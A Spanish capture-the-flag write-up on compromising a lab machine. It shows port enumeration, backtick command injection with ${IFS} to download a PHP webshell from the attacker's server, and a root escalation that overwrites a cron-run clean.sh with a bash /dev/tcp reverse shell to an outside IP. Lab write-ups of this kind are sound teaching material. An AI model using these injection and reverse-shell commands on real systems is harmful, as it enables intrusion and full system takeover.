## Resumen

Es una máquina de dificultad media en la que abusamos de una inyección de comandos en un script PHP para conseguir acceso inicial, y luego escalamos privilegios abusando de otro script (`clean.sh`) que se ejecuta automáticamente.


## Enumeración

Empiezo con un ping a la máquina para saber qué SO usa.

`ping -c 1 <vmip>`
`64 bytes from 10.130.166.143: icmp_seq=1 ttl=62 time=29.4 ms`

Sigo con nmap escaneando los puertos.

`nmap -sVC -p- --min-rate 5000  <vmip>  -oG nmap`
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 65:1b:fc:74:10:39:df:dd:d0:2d:f0:53:1c:eb:6d:ec (RSA)
|   256 c4:28:04:a5:c3:b9:6a:95:5a:4d:7a:6e:46:e2:14:db (ECDSA)
|_  256 ba:07:bb:cd:42:4a:f2:93:d1:05:d0:b3:4c:b1:d9:b1 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_http-server-header: Apache/2.4.29 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Puertos abiertos `80/Apache` y `22/ssh`. A falta de credenciales para el puerto `22`, empiezo por el `80`.



## Análisis puerto 80 

Empiezo entrando a la página para ver qué tiene.

![Página principal de Convert My Video](Imagenes/web.png)

Veo que es una web en la que podemos poner el ID de un vídeo para que nos lo pasen a MP3. Pero antes de intentar nada con esa función hago un escaneo con gobuster.

`gobuster dir -u http://<vmip> -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt`

```
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.130.166.143
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
images               (Status: 301) [Size: 317] [--> http://10.130.166.143/images/]
admin                (Status: 401) [Size: 461]
js                    (Status: 301) [Size: 313] [--> http://10.130.166.143/js/]
tmp                   (Status: 301) [Size: 314] [--> http://10.130.166.143/tmp/]
server-status         (Status: 403) [Size: 279]
Progress: 220557 / 220557 (100.00%)
===============================================================
Finished
===============================================================
```

Con esto ya tendríamos la respuesta a la primera pregunta: `admin`.

Al intentar entrar salta un login de autenticación básica de Apache.

![Prompt de autenticación básica](Imagenes/login.png)

En los demás subdirectorios no se puede entrar, así que sigo con la función de la página principal.

Al ver el código fuente de la página puedo ver qué hace la web para convertir el vídeo.

```js
$(function () {
    $("#convert").click(function () {
        $("#message").html("Converting...");
        $.post("/", { yt_url: "https://www.youtube.com/watch?v=" + $("#ytid").val() }, function (data) {
            try {
                data = JSON.parse(data);
                if(data.status == "0"){
                    $("#message").html("<a href='" + data.result_url + "'>Download MP3</a>");
                }
                else{
                    console.log(data);
                    $("#message").html("Oops! something went wrong");
                }
            } catch (error) {
                console.log(data);
                $("#message").html("Oops! something went wrong");
            }
        });
    });

});
```

Se ve que el propio script crea toda la URL de YouTube, y el usuario solo controla el ID. Como la máquina no tiene salida a internet, al usar la función normal esta se queda colgada esperando la descarga.

## Explotación

Pruebo a inyectar comandos en el parámetro usando backticks y funciona: `` `id` ``.

![Inyección de comandos con backticks](Imagenes/burp-pwd.png)

Con la inyección de comandos confirmada, sigo intentando conseguir acceso inicial con una reverse shell.

Empiezo levantando un servidor HTTP para servir mi payload:

`python3 -m http.server 8000`

Uso `${IFS}` en vez de espacios, porque si no el comando se corta al llegar al primer espacio del parámetro. Con eso mando el payload para que la máquina se descargue una webshell en PHP (`shell.php`) alojada en mi servidor:

![Descarga de shell.php vía inyección de comandos](Imagenes/burp-wget.png)

Como el comando se ejecuta desde el directorio raíz de la web, el `wget` deja `shell.php` directamente accesible desde el navegador.

Pongo el listener:

`nc -lvnp 4444`

Y visito `http://<vmip>/shell.php` para que se ejecute la webshell y me dé la conexión.

Con esto consigo acceso como `www-data`. Dentro encuentro la primera flag en `/var/www/html/admin/flag.txt`.

```
cat flag.txt
flag{0d8486a0c0c4250********}
```

También hay un usuario en `.htpasswd`:

```
cat .htpasswd
itsmeadmin:$apr1$tbcm2uwv$UP1ylvgp4.zLKxWj8mc6y/
```

Como ya tengo acceso no lo necesito aunque hubiera sido otra forma de acceder interesante.

## Escalada de privilegios

Empiezo estabilizando la shell.

```
script /dev/null -c bash
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
export SHELL=bash
```

Después de buscar un rato, encuentro un script con permisos de escritura en `/var/www/html/tmp` llamado `clean.sh`.

Veo qué hace:

```
cat clean.sh
rm -rf downloads
```

Borra `downloads`, así que para comprobar si se ejecuta cada cierto tiempo creo un archivo con ese nombre:

`touch downloads`

Y en menos de 30 segundos el archivo desaparece, confirmando que algo lo ejecuta periódicamente.

Para escalar privilegios, sobrescribo el script con una reverse shell. Primero pongo el listener:

`nc -lvnp 4444`

Y reescribo `clean.sh`:

`echo "bash -i >& /dev/tcp/192.168.146.38/4444 0>&1" > clean.sh`

Al cabo de un tiempo me conecto como `root`.

Encuentro la flag en `/root`:

```
cat root.txt 
flag{d9b368018e912b541a*********}
```

Dando así por completada la máquina.


## Flujo de ataque

1. **Enumeración:** Se encuentran los puertos `22/ssh` y `80/Apache`.
2. **Análisis puerto 80:** Se encuentran algunos subdirectorios como `/admin` y `/tmp` vía gobuster. Leemos el código del script que convierte el vídeo a MP3 para poder explotarlo.
3. **Explotación:** Se consigue inyección de comandos en el parámetro del ID de YouTube, subiendo una webshell mediante `${IFS}` y consiguiendo acceso inicial como `www-data`.
4. **Escalada de privilegios:** Se escala abusando del script `clean.sh`, escribible y ejecutado automáticamente. Al sobrescribirlo con una reverse shell y esperar a que se ejecute, se consigue acceso como `root`.